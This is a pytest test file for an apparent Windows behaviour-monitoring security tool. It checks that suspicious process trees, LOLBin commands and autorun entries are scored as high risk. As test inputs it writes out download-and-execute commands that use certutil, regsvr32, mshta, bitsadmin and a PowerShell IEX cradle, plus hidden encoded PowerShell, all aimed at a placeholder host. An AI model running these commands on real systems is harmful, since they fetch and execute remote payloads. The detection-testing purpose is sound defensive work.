from types import SimpleNamespace

import pytest

from aegis.db import DB
from aegis.protection.behavior import BehaviorMonitor, score_autorun, score_process


class FakeBus:
    def __init__(self):
        self.events = []

    def publish(self, topic, payload):
        self.events.append((topic, payload))


@pytest.fixture
def core(tmp_path):
    db = DB(tmp_path / "aegis.db")
    yield SimpleNamespace(settings={"behavior": {}}, db=db, bus=FakeBus())
    db.close()


WIN = "c:\\windows"


def P(pid, name, exe="", cmd="", ppid=0, ct=1.0):
    return {"pid": pid, "ppid": ppid, "name": name, "exe": exe, "cmdline": cmd.split() if cmd else [],
            "create_time": ct, "username": "PC\\u"}


WORD = P(10, "WINWORD.EXE", r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE")
EXPLORER = P(5, "explorer.exe", r"C:\Windows\explorer.exe")


def test_office_spawning_encoded_powershell_is_high():
    ps = P(11, "powershell.exe", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
           "powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA", ppid=10)
    score, reasons, mitre = score_process(ps, WORD, WIN)
    assert score >= 85
    assert any("Office application" in r for r in reasons)
    assert "PowerShell encoded command" in reasons and "PowerShell hidden window" in reasons
    assert "T1059.001" in mitre and "T1204.002" in mitre


def test_benign_process_scores_zero():
    np = P(12, "notepad.exe", r"C:\Windows\System32\notepad.exe", "notepad C:\\x.txt", ppid=5)
    assert score_process(np, EXPLORER, WIN)[0] == 0
    ps = P(13, "powershell.exe", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
           "powershell -File C:\\scripts\\build.ps1", ppid=5)
    assert score_process(ps, EXPLORER, WIN)[0] < 30


@pytest.mark.parametrize("name,cmd,minimum", [
    ("regsvr32.exe", "regsvr32 /s /n /u /i:http://x.invalid/a.sct scrobj.dll", 45),
    ("certutil.exe", "certutil -urlcache -split -f http://x.invalid/p.exe C:\\Users\\u\\AppData\\p.exe", 40),
    ("mshta.exe", "mshta javascript:a=GetObject('script:http://x.invalid/a')", 40),
    ("bitsadmin.exe", "bitsadmin /transfer job http://x.invalid/a C:\\Users\\Public\\a.exe", 35),
    ("rundll32.exe", "rundll32 C:\\Users\\u\\AppData\\Local\\Temp\\x.dll,#1", 35),
    ("powershell.exe", "powershell IEX (New-Object Net.WebClient).DownloadString('http://x.invalid')", 30),
])
def test_lolbin_and_cradle_rules(name, cmd, minimum):
    proc = P(20, name, f"C:\\Windows\\System32\\{name}", cmd, ppid=5)
    assert score_process(proc, EXPLORER, WIN)[0] >= minimum


def test_masquerade_and_temp_execution():
    fake = P(30, "svchost.exe", r"C:\Users\u\AppData\Roaming\svchost.exe", ppid=5)
    score, reasons, _ = score_process(fake, EXPLORER, WIN)
    assert score >= 50 and any("outside Windows directory" in r for r in reasons)
    dropped = P(31, "invoice.pdf.exe", r"C:\Users\u\Downloads\invoice.pdf.exe", ppid=10)
    score, reasons, _ = score_process(dropped, WORD, WIN)
    assert score >= 50 and "Double extension executable" in reasons
    gone = dict(P(32, "a.exe", r"C:\Users\u\AppData\Local\Temp\a.exe"), exe_exists=False)
    assert any("no longer exists" in r for r in score_process(gone, None, WIN)[1])


def test_tick_alerts_new_processes_once(core):
    core.settings["behavior"]["analyze_existing"] = False
    sus = P(11, "powershell.exe", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA", ppid=10, ct=2.0)
    tables = [[EXPLORER, WORD, dict(sus, pid=99, create_time=0.5)], [EXPLORER, WORD, sus], [EXPLORER, WORD, sus]]
    bm = BehaviorMonitor(core, process_lister=lambda: tables.pop(0), autorun_reader=dict)
    assert bm.tick() == []          # baseline only (pre-existing pid 99 not analyzed)
    alerts = bm.tick()
    assert len(alerts) == 1 and alerts[0]["pid"] == 11 and alerts[0]["parent"]["name"] == "WINWORD.EXE"
    assert alerts[0]["reasons"] and alerts[0]["severity"] in ("high", "critical")
    assert core.bus.events[-1][0] == "alert" and core.bus.events[-1][1]["module"] == "behavior"
    assert bm.tick() == []          # same (pid, create_time) not re-alerted
    assert core.db.query("SELECT * FROM events WHERE module='behavior' AND level='warning'")


def test_persistence_baseline_persisted_and_diffed(core):
    snap = {"reg:HKCU\\Run\\OneDrive": r"C:\Program Files\OneDrive\OneDrive.exe /background",
            "task:\\Microsoft\\Update": "Microsoft\\Update"}
    bm = BehaviorMonitor(core, process_lister=list, autorun_reader=lambda: dict(snap))
    assert bm.check_persistence() == []
    assert core.db.query("SELECT * FROM events WHERE message='autorun_baseline'")

    # new monitor instance (e.g. after restart) loads the baseline from db events
    snap2 = dict(snap)
    del snap2["task:\\Microsoft\\Update"]
    snap2["reg:HKCU\\Run\\Updater"] = r"powershell -w hidden -enc AAAA C:\Users\u\AppData\Roaming\u.ps1"
    bm2 = BehaviorMonitor(core, process_lister=list, autorun_reader=lambda: dict(snap2))
    alerts = bm2.check_persistence()
    assert len(alerts) == 1
    a = alerts[0]
    assert a["kind"] == "persistence" and a["location"] == "reg:HKCU\\Run\\Updater" and a["score"] >= 65
    assert bm2.check_persistence() == []   # baseline updated


def test_score_autorun_benign_vs_bad():
    assert score_autorun("startup:x.lnk", r"C:\Program Files\App\app.exe")[0] == 30
    assert score_autorun("reg:x", "mshta http://x.invalid/a.hta")[0] >= 70


def test_alert_rate_limit(core):
    core.settings["behavior"]["max_alerts_per_min"] = 2
    procs = [P(100 + i, "svchost.exe", rf"C:\Users\u\AppData\x{i}\svchost.exe", ppid=5, ct=float(i))
             for i in range(5)]
    bm = BehaviorMonitor(core, process_lister=lambda: [EXPLORER] + procs, autorun_reader=dict)
    assert len(bm.tick()) == 2
    assert bm.status()["suppressed"] == 3


def test_failures_are_contained(core):
    def boom():
        raise RuntimeError("no access")
    bm = BehaviorMonitor(core, process_lister=boom, autorun_reader=boom)
    assert bm.tick() == [] and bm.check_persistence() == []
    assert core.db.query("SELECT * FROM events WHERE module='behavior' AND level='error'")


def test_start_stop(core):
    core.settings["behavior"].update(interval_s=0.01)
    bm = BehaviorMonitor(core, process_lister=lambda: [EXPLORER], autorun_reader=dict)
    assert bm.start()["running"]
    import time
    time.sleep(0.1)
    assert bm.stop()["running"] is False
    assert bm.stats["ticks"] >= 1
